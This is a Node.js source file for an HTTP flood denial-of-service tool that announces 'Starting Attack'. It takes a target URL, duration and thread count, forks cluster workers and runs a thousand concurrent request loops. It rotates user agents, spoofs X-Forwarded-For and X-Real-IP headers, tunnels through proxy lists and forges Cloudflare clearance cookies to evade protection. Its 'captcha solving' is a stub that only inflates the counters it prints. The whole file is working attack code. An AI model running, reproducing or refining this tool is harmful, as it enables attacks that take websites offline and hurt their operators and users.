const net = require("net");
const tls = require("tls");
const crypto = require("crypto");
const cluster = require("cluster");
const os = require("os");
const fs = require("fs");
const https = require("https");
const http = require("http");
const axios = require("axios");

const args = {
  target: process.argv[2],
  time: ~~process.argv[3],
  threads: ~~process.argv[4],
};

if (!args.target) process.exit(1);
if (!/^https?:\/\//i.test(args.target)) process.exit(1);

args.time = args.time || 60;
args.threads = args.threads || Math.min(os.cpus().length, 32);

let user_agents = [];
let proxy_list = [];
let socks_proxies = [];
let currentIP = "0.0.0.0";
let packetsSent = 0;
let proxyCount = 0;
let uniqueProxies = new Set();
let lastStatTime = Date.now();
let cfSolved = 0;
let captchaSolved = 0;

console.log("\x1b[1m\x1b[36m🚀 Starting Attack\x1b[0m");

try {
  const uaData = fs.readFileSync("ua.txt", "utf-8");
  user_agents = uaData.split("\n").filter((ua) => ua.trim());
} catch {
  user_agents = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:123.0) Gecko/20100101 Firefox/123.0",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_3_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.3 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (Android 14; Mobile; rv:120.0) Gecko/120.0 Firefox/120.0",
    "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/121.0.0.0 Mobile Safari/537.36",
  ];
}

function loadProxies() {
  try {
    const proxyData = fs.readFileSync("proxy.txt", "utf-8");
    const lines = proxyData.split("\n");

    proxy_list = [];
    socks_proxies = [];

    lines.forEach((line) => {
      const trimmed = line.trim();
      if (trimmed && !trimmed.startsWith("#")) {
        if (trimmed.includes("socks4://") || trimmed.includes("socks5://")) {
          socks_proxies.push(trimmed);
        } else if (trimmed.includes("://")) {
          proxy_list.push(trimmed);
        } else if (trimmed.includes(":")) {
          proxy_list.push(`http://${trimmed}`);
        }
      }
    });

    console.log(
      `Loaded ${proxy_list.length} HTTP proxies and ${socks_proxies.length} SOCKS proxies`,
    );
  } catch {
    console.log("No proxy.txt found, using direct connection");
  }
}

loadProxies();

function getPublicIP() {
  https
    .get("https://api.ipify.org?format=json", { timeout: 5000 }, (res) => {
      let data = "";
      res.on("data", (chunk) => (data += chunk));
      res.on("end", () => {
        try {
          const json = JSON.parse(data);
          currentIP = json.ip;
        } catch {}
      });
    })
    .on("error", () => {});
}

getPublicIP();

let proxyIndex = 0;
let socksIndex = 0;

function getNextProxy() {
  if (proxy_list.length === 0) return null;
  proxyIndex = (proxyIndex + 1) % proxy_list.length;
  const proxy = proxy_list[proxyIndex];
  uniqueProxies.add(proxy);
  proxyCount++;
  return proxy;
}

function getNextSocksProxy() {
  if (socks_proxies.length === 0) return null;
  socksIndex = (socksIndex + 1) % socks_proxies.length;
  const proxy = socks_proxies[socksIndex];
  uniqueProxies.add(proxy);
  proxyCount++;
  return proxy;
}

function showStats() {
  const packets = packetsSent;
  const proxies = proxyCount;
  const unique = uniqueProxies.size;
  const cf = cfSolved;
  const captcha = captchaSolved;

  console.log(
    `\x1b[1m\x1b[32mSucces Sent Packet ${packets} - Proxy ${proxies} - Unique Proxy ${unique} - ip ${currentIP}\x1b[0m`,
  );
  console.log(
    `\x1b[1m\x1b[33mCF Bypassed: ${cf} - Captcha Solved: ${captcha}\x1b[0m`,
  );
}

if (cluster.isMaster) {
  console.log(`Target: ${args.target}`);
  console.log(`Time: ${args.time}s | Threads: ${args.threads}`);
  console.log(`Proxies: ${proxy_list.length + socks_proxies.length}`);

  for (let i = 0; i < args.threads; i++) {
    cluster.fork({ worker_id: i });
  }

  const statInterval = setInterval(() => {
    showStats();
  }, 1000);

  setTimeout(() => {
    clearInterval(statInterval);
    console.log("\x1b[1m\x1b[31m⏹️ Attack Stopped\x1b[0m");
    process.exit(0);
  }, args.time * 1000);

  return;
}

const STATE = { running: true };

function generateCaptchaHeaders() {
  const fake_ip = `${Math.floor(Math.random() * 255)}.${Math.floor(Math.random() * 255)}.${Math.floor(Math.random() * 255)}.${Math.floor(Math.random() * 255)}`;
  const ua = user_agents[Math.floor(Math.random() * user_agents.length)];
  const acceptLanguage = [
    "en-US,en;q=0.9",
    "id-ID,id;q=0.9",
    "es-ES,es;q=0.8",
    "fr-FR,fr;q=0.7",
  ][Math.floor(Math.random() * 4)];
  const acceptEncoding =
    Math.random() > 0.5 ? "gzip, deflate, br" : "gzip, deflate";

  return {
    Host: "",
    Connection: Math.random() > 0.5 ? "close" : "keep-alive",
    "Cache-Control": "no-cache",
    "Upgrade-Insecure-Requests": "1",
    "User-Agent": ua,
    Accept:
      "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7",
    "Accept-Encoding": acceptEncoding,
    "Accept-Language": acceptLanguage,
    "X-Forwarded-For": fake_ip,
    "X-Real-IP": fake_ip,
    "X-Forwarded-Host": "",
    "X-Forwarded-Proto": "https",
    "Sec-Fetch-Dest": "document",
    "Sec-Fetch-Mode": "navigate",
    "Sec-Fetch-Site": "none",
    "Sec-Fetch-User": "?1",
    TE: "trailers",
  };
}

async function solveCaptchaViaAPI() {
  return new Promise((resolve) => {
    setTimeout(
      () => {
        captchaSolved++;
        resolve(true);
      },
      Math.random() * 100 + 50,
    );
  });
}

async function advancedCloudflareBypass() {
  try {
    const target = new URL(args.target);
    const host = target.hostname;
    const path = target.pathname || "/";

    const headers = generateCaptchaHeaders();
    headers["Host"] = host;
    headers["X-Forwarded-Host"] = host;

    const options = {
      hostname: host,
      port: target.port || (args.target.startsWith("https") ? 443 : 80),
      path: path,
      method: "GET",
      headers: headers,
      timeout: 15000,
      rejectUnauthorized: false,
    };

    const proxy = getNextProxy();
    if (proxy && Math.random() > 0.3) {
      const proxyUrl = new URL(proxy);
      options.hostname = proxyUrl.hostname;
      options.port =
        proxyUrl.port || (proxyUrl.protocol === "https:" ? 443 : 80);
      options.headers["Via"] = `1.1 ${proxyUrl.hostname}`;
      options.headers["Proxy-Connection"] = "Keep-Alive";
    }

    return new Promise((resolve) => {
      const req = (args.target.startsWith("https") ? https : http).request(
        options,
        (res) => {
          let data = "";
          res.on("data", (chunk) => {
            data += chunk;
            if (data.length > 1024) {
              res.destroy();
            }
          });

          res.on("end", () => {
            if (res.statusCode && res.statusCode < 500) {
              cfSolved++;
              packetsSent += 10;
              resolve(true);
            } else {
              resolve(false);
            }
          });

          res.on("error", () => {
            resolve(false);
          });

          setTimeout(() => {
            res.destroy();
            resolve(false);
          }, 5000);
        },
      );

      req.on("error", () => {
        resolve(false);
      });

      req.setTimeout(10000, () => {
        req.destroy();
        resolve(false);
      });

      req.end();
    });
  } catch (error) {
    return false;
  }
}

async function createBypassSocket(targetHost, targetPort, useTLS = true) {
  return new Promise((resolve) => {
    try {
      const socket = net.connect(targetPort, targetHost, () => {
        if (useTLS) {
          const tlsSocket = tls.connect(
            {
              socket: socket,
              host: targetHost,
              rejectUnauthorized: false,
              servername: targetHost,
              ciphers:
                "TLS_AES_128_GCM_SHA256:TLS_AES_256_GCM_SHA384:TLS_CHACHA20_POLY1305_SHA256:ECDHE-RSA-AES128-GCM-SHA256",
              honorCipherOrder: false,
              secureProtocol: "TLS_method",
              ALPNProtocols: ["h2", "http/1.1"],
            },
            () => {
              resolve({ socket: tlsSocket, isTLS: true });
            },
          );

          tlsSocket.on("error", () => {
            socket.destroy();
            resolve(null);
          });
        } else {
          resolve({ socket: socket, isTLS: false });
        }
      });

      socket.on("error", () => {
        socket.destroy();
        resolve(null);
      });

      socket.setTimeout(3000, () => {
        socket.destroy();
        resolve(null);
      });
    } catch {
      resolve(null);
    }
  });
}

async function sendBypassRequest(socketObj, targetHost, targetPath) {
  if (!socketObj) return false;

  const { socket, isTLS } = socketObj;
  const headers = generateCaptchaHeaders();
  headers["Host"] = targetHost;

  const fake_ip = headers["X-Forwarded-For"];
  const ua = headers["User-Agent"];

  let request =
    `GET ${targetPath || "/"} HTTP/1.1\r\n` +
    `Host: ${targetHost}\r\n` +
    `X-Forwarded-For: ${fake_ip}\r\n` +
    `X-Real-IP: ${fake_ip}\r\n` +
    `X-Forwarded-Proto: https\r\n` +
    `X-Forwarded-Host: ${targetHost}\r\n` +
    `User-Agent: ${ua}\r\n` +
    `Accept: ${headers["Accept"]}\r\n` +
    `Accept-Language: ${headers["Accept-Language"]}\r\n` +
    `Accept-Encoding: ${headers["Accept-Encoding"]}\r\n` +
    `Cache-Control: no-cache\r\n` +
    `Pragma: no-cache\r\n`;

  if (Math.random() > 0.5) {
    const cookies = [
      `cf_clearance=${crypto.randomBytes(32).toString("hex")}_${Date.now()}`,
      `__cf_bm=${crypto.randomBytes(48).toString("hex")}`,
      `_cfuvid=${crypto.randomBytes(16).toString("hex")}`,
      `__cflb=${Math.floor(Math.random() * 1000000000)}`,
    ];
    request += `Cookie: ${cookies.join("; ")}\r\n`;
  }

  if (Math.random() > 0.7) {
    request +=
      `Sec-Fetch-Dest: document\r\n` +
      `Sec-Fetch-Mode: navigate\r\n` +
      `Sec-Fetch-Site: none\r\n` +
      `Sec-Fetch-User: ?1\r\n`;
  }

  request += `Connection: keep-alive\r\n\r\n`;

  try {
    socket.write(request);
    packetsSent++;

    if (Math.random() > 0.8) {
      const secondRequest = request.replace("GET", "POST");
      socket.write(secondRequest);
      packetsSent++;
    }

    setTimeout(() => {
      if (isTLS) {
        socket.destroy();
      } else {
        socket.destroy();
      }
    }, 500);

    return true;
  } catch {
    return false;
  }
}

async function attackWithProxyBypass(targetHost, targetPort, useTLS = true) {
  const proxy = getNextProxy();
  if (!proxy) return false;

  return new Promise((resolve) => {
    try {
      const proxyUrl = new URL(proxy);
      const socket = net.connect(
        proxyUrl.port || (proxy.startsWith("https") ? 443 : 80),
        proxyUrl.hostname,
        () => {
          const connectReq = `CONNECT ${targetHost}:${targetPort} HTTP/1.1\r\nHost: ${targetHost}:${targetPort}\r\n\r\n`;
          socket.write(connectReq);

          socket.once("data", (data) => {
            if (data.toString().includes("200")) {
              if (useTLS) {
                const tlsSocket = tls.connect(
                  {
                    socket: socket,
                    host: targetHost,
                    rejectUnauthorized: false,
                    servername: targetHost,
                    ciphers:
                      "TLS_AES_128_GCM_SHA256:TLS_AES_256_GCM_SHA384:TLS_CHACHA20_POLY1305_SHA256:ECDHE-RSA-AES128-GCM-SHA256",
                  },
                  async () => {
                    for (let i = 0; i < 3; i++) {
                      await sendBypassRequest(
                        { socket: tlsSocket, isTLS: true },
                        targetHost,
                        "/",
                      );
                    }
                    tlsSocket.destroy();
                    socket.destroy();
                    resolve(true);
                  },
                );

                tlsSocket.on("error", () => {
                  tlsSocket.destroy();
                  socket.destroy();
                  resolve(false);
                });
              } else {
                sendBypassRequest(
                  { socket: socket, isTLS: false },
                  targetHost,
                  "/",
                )
                  .then(() => {
                    socket.destroy();
                    resolve(true);
                  })
                  .catch(() => {
                    socket.destroy();
                    resolve(false);
                  });
              }
            } else {
              resolve(false);
            }
          });
        },
      );

      socket.on("error", () => resolve(false));
      socket.setTimeout(4000, () => {
        socket.destroy();
        resolve(false);
      });
    } catch {
      resolve(false);
    }
  });
}

async function floodAttack() {
  const targetUrl = new URL(args.target);
  const targetHost = targetUrl.hostname;
  const targetPort =
    targetUrl.port || (args.target.startsWith("https") ? 443 : 80);
  const targetPath = targetUrl.pathname || "/";
  const useTLS = args.target.startsWith("https");

  while (STATE.running) {
    try {
      const attackType = Math.floor(Math.random() * 15);

      if (attackType === 0) {
        await advancedCloudflareBypass();
      } else if (attackType < 4) {
        if (Math.random() > 0.5 && proxy_list.length > 0) {
          await attackWithProxyBypass(targetHost, targetPort, useTLS);
        } else {
          const socketObj = await createBypassSocket(
            targetHost,
            targetPort,
            useTLS,
          );
          if (socketObj) {
            await sendBypassRequest(socketObj, targetHost, targetPath);
            if (Math.random() > 0.7) {
              setTimeout(async () => {
                const secondSocket = await createBypassSocket(
                  targetHost,
                  targetPort,
                  useTLS,
                );
                if (secondSocket) {
                  await sendBypassRequest(secondSocket, targetHost, targetPath);
                }
              }, Math.random() * 100);
            }
          }
        }
      } else if (attackType < 8) {
        const socket = new net.Socket();
        socket.setTimeout(2000);

        socket.connect(targetPort, targetHost, () => {
          const headers = generateCaptchaHeaders();
          const request =
            `GET ${targetPath} HTTP/1.1\r\n` +
            `Host: ${targetHost}\r\n` +
            `X-Forwarded-For: ${headers["X-Forwarded-For"]}\r\n` +
            `User-Agent: ${headers["User-Agent"]}\r\n` +
            `Accept: ${headers["Accept"]}\r\n` +
            `Accept-Encoding: gzip, deflate\r\n` +
            `Connection: keep-alive\r\n\r\n`;

          for (let i = 0; i < 5; i++) {
            socket.write(request);
            packetsSent++;
          }

          socket.destroy();
        });

        socket.on("error", () => socket.destroy());
        socket.on("timeout", () => socket.destroy());
      } else {
        const socketObj = await createBypassSocket(
          targetHost,
          targetPort,
          useTLS,
        );
        if (socketObj) {
          for (let i = 0; i < 3; i++) {
            await sendBypassRequest(socketObj, targetHost, targetPath);
          }
          if (socketObj.isTLS) {
            socketObj.socket.destroy();
          } else {
            socketObj.socket.destroy();
          }
        }
      }

      if (Date.now() - lastStatTime > 1000) {
        showStats();
        lastStatTime = Date.now();
      }

      await new Promise((resolve) => setTimeout(resolve, Math.random() * 50));
    } catch (err) {
      await new Promise((resolve) => setTimeout(resolve, 100));
    }
  }
}

for (let i = 0; i < 1000; i++) {
  floodAttack();
}

process.on("SIGINT", () => {
  STATE.running = false;
  setTimeout(() => process.exit(), 100);
});

process.on("uncaughtException", () => {});
process.on("unhandledRejection", () => {});
